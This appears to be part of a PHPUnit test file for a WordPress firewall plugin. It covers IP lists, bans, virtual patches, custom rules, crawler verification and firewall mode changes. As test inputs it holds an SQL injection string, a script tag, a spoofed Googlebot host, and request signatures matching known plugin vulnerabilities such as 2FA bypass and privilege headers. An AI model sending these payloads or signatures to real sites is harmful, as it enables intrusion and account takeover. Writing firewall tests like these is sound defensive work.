		$row = Log::query( [ 'search' => $ref ] )['items'][0];
		$this->assertSame( 2, $row['hits'] );
		$this->assertSame( 'rows[*][html]', $row['matches'][0]['field'] );

		$answer = $this->rest( 'POST', "/firewall/events/{$row['id']}/legit", [ 'days' => 30 ] );
		$this->assertSame( 200, $answer->get_status(), (string) wp_json_encode( $answer->get_data() ) );
		$this->assertSame( 'legit', Log::get( $row['id'] )['review'] );
		$this->assertSame( 'allowed', self::action( $bad )['action'] );
		$this->assertSame( 'blocked', self::action( [ 'uri' => '/other/' ] + $bad )['action'], 'Another address is still checked.' );
		$this->assertSame( 'blocked', self::action( [ 'body' => [ 'other' => '<script>' ] ] + $bad )['action'], 'Another field is still checked.' );
		$rows = Exceptions::all();
		$this->assertGreaterThan( time() + 29 * DAY_IN_SECONDS, $rows[0]['expires_at'] );
		$rows[0]['expires_at'] = time() - 1;
		Config::save_rows( 'exceptions', $rows );
		$this->assertSame( 'blocked', self::action( $bad )['action'], 'An expired exception no longer counts.' );
	}

	public function test_address_lists(): void {
		Lists::add( 'block', '198.51.100.0/22', '', 0 );
		Lists::add( 'block', '2001:db8:1::/48', '', 0 );
		Lists::add( 'allow', '198.51.100.7', '', 1 );
		$this->assertSame( 'block', Lists::find( '198.51.103.255' ) );
		$this->assertSame( '', Lists::find( '198.51.104.0' ) );
		$this->assertSame( 'allow', Lists::find( '198.51.100.7' ) );
		$this->assertSame( 'block', Lists::find( '2001:db8:1:ffff::1' ) );
		$this->assertSame( '', Lists::find( '2001:db8:2::1' ) );
		$this->assertSame( '', Lists::find( '' ) );
		$this->assertCount( 3, Lists::all() );
		foreach ( [ 'x', '1.2.3.4/99', '0.0.0.0/0', '::/0' ] as $bad ) {
			try {
				Lists::add( 'block', $bad, '', 0 );
				$this->fail( $bad );
			} catch ( \InvalidArgumentException ) {
				$this->addToAssertionCount( 1 );
			}
		}
		foreach ( Lists::all() as $row ) {
			Lists::remove( $row['id'] );
		}
		$this->assertSame( '', Lists::find( '198.51.103.255' ) );
	}

	public function test_bans(): void {
		$seen = [];
		$hook = static function ( ...$a ) use ( &$seen ) {
			$seen[] = $a;
		};
		add_action( 'alastor_ip_banned', $hook, 10, 3 );
		$this->assertNull( Bans::find( self::IP ) );
		$this->assertTrue( Bans::add( self::IP, 'Test', 600, 'AL-FW-SQL-001' ) );
		$this->assertSame( [ self::IP, 'Test' ], array_slice( $seen[0], 0, 2 ) );
		$this->assertEqualsWithDelta( time() + 600, $seen[0][2], 3 );
		Bans::add( self::IP, 'Test', 600 );
		Bans::add( self::IP, 'Test', 600 );
		$this->assertEqualsWithDelta( time() + 2400, Bans::find( self::IP )['until'], 3 );
		$finding = Findings::query( [ 'module' => 'firewall', 'object' => self::IP ] )['items'][0] ?? null;
		$this->assertSame( 'firewall.repeated_attacks', $finding['type'] ?? '' );
		do_action( 'alastor_unlock', [ 'ip' => self::IP, 'all' => false ] );
		$this->assertNull( Bans::find( self::IP ) );
		$this->assertFalse( Bans::add( '10.0.0.5', 'x', 60 ), 'A private address is not banned by itself.' );
		update_option( 'alastor_fw_proxy', [ 'ip' => '9.9.9.9', 'header' => 'X-Forwarded-For' ] );
		$this->assertFalse( Bans::add( self::IP, 'x', 60 ), 'No bans behind a proxy that is not set up.' );
		remove_action( 'alastor_ip_banned', $hook );
	}

	public function test_counters(): void {
		$this->assertSame( [ 1, 2, 3 ], [ Bans::hit( 'rate', self::IP, 60 ), Bans::hit( 'rate', self::IP, 60 ), Bans::hit( 'rate', self::IP, 60 ) ] );
		$this->assertSame( 1, Bans::hit( 'strike', self::IP, 60 ) );
		Bans::lift( self::IP );
		$this->assertSame( 1, Bans::hit( 'rate', self::IP, 60 ) );
	}

	public function test_virtual_patches_follow_the_version(): void {
		$this->assertSame( [ 'AL-VP-001' => '9.1.1' ], Patches::applicable( [ 'plugin:really-simple-ssl' => '9.1.1' ] ) );
		$this->assertSame( [], Patches::applicable( [ 'plugin:really-simple-ssl' => '9.1.2' ] ) );
		$this->assertSame( [], Patches::applicable( [ 'plugin:woocommerce-payments' => '5.0.4' ] ) );
		$this->assertSame( [ 'AL-VP-003' => '5.6.1' ], Patches::applicable( [ 'plugin:woocommerce-payments' => '5.6.1' ] ) );
		$all  = array_fill_keys( array_slice( array_keys( Rules::load( 'firewall/patches' ) ), 0, 8 ), '1' );
		$hits = static fn( array $r, string $trust = '', ?array $on = null ) => array_column( Patches::match( Request::make( $r ), $trust, $on ?? $all ), 'id' );
		$this->assertSame( [ 'AL-VP-001' ], $hits( [ 'method' => 'POST', 'uri' => '/wp-json/reallysimplessl/v1/two_fa/skip_onboarding' ] ) );
		$this->assertSame( [ 'AL-VP-001' ], $hits( [ 'method' => 'POST', 'uri' => '/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding' ] ) );
		$this->assertSame( [ 'AL-VP-002' ], $hits( [ 'cookies' => [ 'litespeed_hash' => 'a', 'litespeed_role' => '1' ] ] ) );
		$this->assertSame( [ 'AL-VP-003' ], $hits( [ 'headers' => [ 'X-WCPAY-PLATFORM-CHECKOUT-USER' => '1' ] ] ) );
		$this->assertSame( [ 'AL-VP-005' ], $hits( [ 'method' => 'POST', 'body' => [ 'wp_cápàbilities' => [ 'x' => '1' ] ] ] ) );
		$this->assertSame( [ 'AL-VP-006' ], $hits( [ 'method' => 'POST', 'uri' => '/wp-json/bricks/v1/render_element' ] ) );
		$this->assertSame( [], $hits( [ 'method' => 'POST', 'uri' => '/wp-json/bricks/v1/render_element' ], 'editor' ) );
		$this->assertSame( [], $hits( [ 'method' => 'POST', 'uri' => '/wp-json/bricks/v1/render_element' ], '', [] ) );
	}

	public function test_own_rules(): void {
		$row = Custom::save( [ 'title' => 'Old form', 'action' => 'block', 'conditions' => [ [ 'field' => 'path', 'op' => 'pattern', 'value' => '/old/*/send' ], [ 'field' => 'body', 'op' => 'contains', 'value' => 'casino' ] ] ] );
		$v   = self::action( [ 'method' => 'POST', 'uri' => '/old/a/b/send', 'body' => [ 't' => 'Best CASINO' ] ], '', 'monitor' );
		$this->assertSame( 'blocked', $v['action'], 'An own rule that blocks also blocks in monitor mode.' );
		$this->assertSame( 'allowed', self::action( [ 'method' => 'POST', 'uri' => '/old/a/b/send', 'body' => [ 't' => 'x' ] ] )['action'] );
		Custom::remove( $row['id'] );
		$this->assertSame( [], Custom::all() );
		foreach ( [ [ [ 'field' => 'path', 'op' => 'starts', 'value' => '/' ] ], [], [ [ 'field' => 'path', 'op' => 'not_contains', 'value' => 'x' ] ], [ [ 'field' => 'path', 'op' => 'pattern', 'value' => '*' ] ] ] as $bad ) {
			try {
				Custom::save( [ 'title' => 'x', 'action' => 'block', 'conditions' => $bad ] );
				$this->fail( 'saved' );
			} catch ( \InvalidArgumentException ) {
				$this->addToAssertionCount( 1 );
			}
		}
	}

	public function test_crawlers(): void {
		$bot = Bots::claimed( 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' );
		$this->assertSame( 'Googlebot', $bot['name'] );
		$this->assertNull( Bots::claimed( 'Mozilla/5.0 (Windows NT 10.0) Chrome/140.0' ) );
		$ask = static function ( string $name, ?array $ips ) use ( $bot ) {
			Bots::$resolver = static fn() => [ 'name' => $name, 'ips' => $ips ];
			return Bots::verify( self::IP, $bot );
		};
		$this->assertSame( 'verified', $ask( 'crawl-1.googlebot.com', [ self::IP ] ) );
		$this->assertSame( 'verified', Bots::known( self::IP, 'Googlebot' ) );
		$this->assertSame( 'fake', $ask( 'crawl-1.googlebot.com', [ '9.9.9.9' ] ) );
		$this->assertSame( 'fake', $ask( 'googlebot.com.evil.example', [ self::IP ] ) );
		$this->assertSame( 'unknown', $ask( '', null ) );
		$this->assertSame( 'unknown', $ask( 'crawl-1.googlebot.com', null ) );
		delete_transient( 'alastor_fwb_' . md5( self::IP . '|Googlebot' ) );
	}

	public function test_lockdown_blocks_and_returns_to_the_saved_mode(): void {
		$this->assertSame( 'monitor', Config::mode() );
		$this->assertTrue( apply_filters( 'alastor_lockdown_firewall', false, true ) );
		$this->assertSame( 'block', Config::mode() );
		apply_filters( 'alastor_lockdown_firewall', false, false );
		$this->assertSame( 'monitor', Config::mode() );
	}

	public function test_mode_needs_a_confirmation(): void {
		$this->assertSame( 401, rest_do_request( new WP_REST_Request( 'GET', '/alastor/v1/firewall/summary' ) )->get_status() );
		$this->assertSame( 409, $this->rest( 'POST', '/firewall/mode', [ 'mode' => 'block', 'token' => 'x' ] )->get_status() );
		$shown = $this->rest( 'POST', '/firewall/mode/preview', [ 'mode' => 'block' ] )->get_data();
		$this->assertNotEmpty( $shown['preview']['changes'] );
		$this->assertSame( 200, $this->rest( 'POST', '/firewall/mode', [ 'mode' => 'block', 'token' => $shown['token'] ] )->get_status() );
		$this->assertSame( 'block', Config::mode() );
	}

	/** After quiet days ALASTOR suggests blocking. Nothing is switched on by itself. */
	public function test_blocking_is_suggested_after_quiet_days(): void {
		global $wpdb;
		$wpdb->query( 'DELETE FROM ' . Db::table( 'fw_events' ) );
		$ago  = static fn( int $days ) => update_option( 'alastor_fw_watch', [ 'since' => time() - $days * DAY_IN_SECONDS - 60 ] );
		$row  = static fn() => array_values( array_filter( Alastor\Core\Plugin::modules()['firewall']->overview()['next'], static fn( $n ) => isset( $n['suggest'] ) ) );
		$this->assertNull( Ready::state(), 'The first look starts the count.' );
		$ago( 6 );
		$this->assertNull( Ready::state() );
		$this->assertSame( [], $row() );
		$ago( 8 );
		$this->assertSame( [ 'days' => 8, 'open' => 0 ], Ready::state() );
		$this->assertCount( 1, $row() );
		$this->assertSame( 8, $this->rest( 'GET', '/firewall/summary' )->get_data()['suggest']['days'] );
		$this->assertSame( 'monitor', Config::mode(), 'Only a person switches.' );

		// A request of somebody who was signed in would have been stopped: look first.
		$request = Request::make( [ 'uri' => '/?id=1+union+select+1,2', 'ip' => self::IP ] );
		$found   = Engine::decide( Engine::inspect( $request ), 'monitor' );
		Log::add( $request, $found, 1 );
		$this->assertNull( Ready::state() );
		$id = Log::query( [ 'ip' => self::IP ] )['items'][0]['id'];
		$this->rest( 'POST', "/firewall/events/$id/attack" );
		$this->assertSame( [ 'days' => 8, 'open' => 0 ], Ready::state() );

		// A wrong hit starts the count again, a change of the mode too.
		$this->rest( 'POST', "/firewall/events/$id/legit" );
		$this->assertNull( Ready::state() );
		$ago( 9 );
		Settings::update( 'firewall', [ 'mode' => 'block' ] );
		$this->assertNull( Ready::state() );
		Settings::update( 'firewall', [ 'mode' => 'monitor' ] );
		$this->assertNull( Ready::state() );

		// Put away means put away.
		$this->clean();
		$ago( 9 );
		$this->assertNotNull( Ready::state() );
		$this->assertSame( 401, rest_do_request( ( static function () {
			wp_set_current_user( 0 );
			return new WP_REST_Request( 'POST', '/alastor/v1/firewall/suggestion/hide' );
		} )() )->get_status() );
		$this->assertNotNull( Ready::state() );
		$this->assertSame( 200, $this->rest( 'POST', '/firewall/suggestion/hide' )->get_status() );
		$this->assertNull( Ready::state() );
		$this->assertSame( [], array_filter( Alastor\Core\Plugin::modules()['firewall']->overview()['next'], static fn( $n ) => 3 === $n['priority'] ) );
	}

	public function test_test_tool(): void {
		$d = $this->rest( 'POST', '/firewall/test', [ 'method' => 'GET', 'uri' => home_url( '/?id=1+union+select+1,2' ) ] )->get_data();
		$this->assertSame( [ 'monitored', 'blocked' ], [ $d['now']['action'], $d['block'] ] );
		$d = $this->rest( 'POST', '/firewall/test', [ 'method' => 'GET', 'uri' => '/shop/' ] )->get_data();
		$this->assertSame( 'allowed', $d['block'] );
		foreach ( [ 'summary', 'events', 'rules', 'addresses', 'exceptions' ] as $path ) {
			$this->assertSame( 200, $this->rest( 'GET', '/firewall/' . $path )->get_status(), $path );
		}
	}

	public function test_early_start_file(): void {
		if ( 'off' !== Loader::state() ) {
			$this->markTestSkipped( 'The early start is in use on this site.' );
		}
		$this->assertTrue( Loader::install() );
		$this->assertSame( 'on', Loader::state() );
		file_put_contents( Loader::target(), '// changed', FILE_APPEND );
		$this->assertSame( 'foreign', Loader::state() );
		$this->assertWPError( Loader::remove() );
		copy( Loader::source(), Loader::target() );
		$this->assertTrue( Loader::remove() );
		$this->assertSame( 'off', Loader::state() );
	}

	private function assertWPError( mixed $value ): void {
		$this->assertInstanceOf( WP_Error::class, $value );
	}

	private function rest( string $method, string $path, array $args = [] ): WP_REST_Response {
		wp_set_current_user( (int) get_users( [ 'role' => 'administrator', 'number' => 1, 'fields' => 'ID' ] )[0] );
		$q = new WP_REST_Request( $method, '/alastor/v1' . $path );
		$q->set_header( 'X-WP-Nonce', wp_create_nonce( 'wp_rest' ) );
		$q->set_body_params( $args );
		return rest_do_request( $q );
	}
}
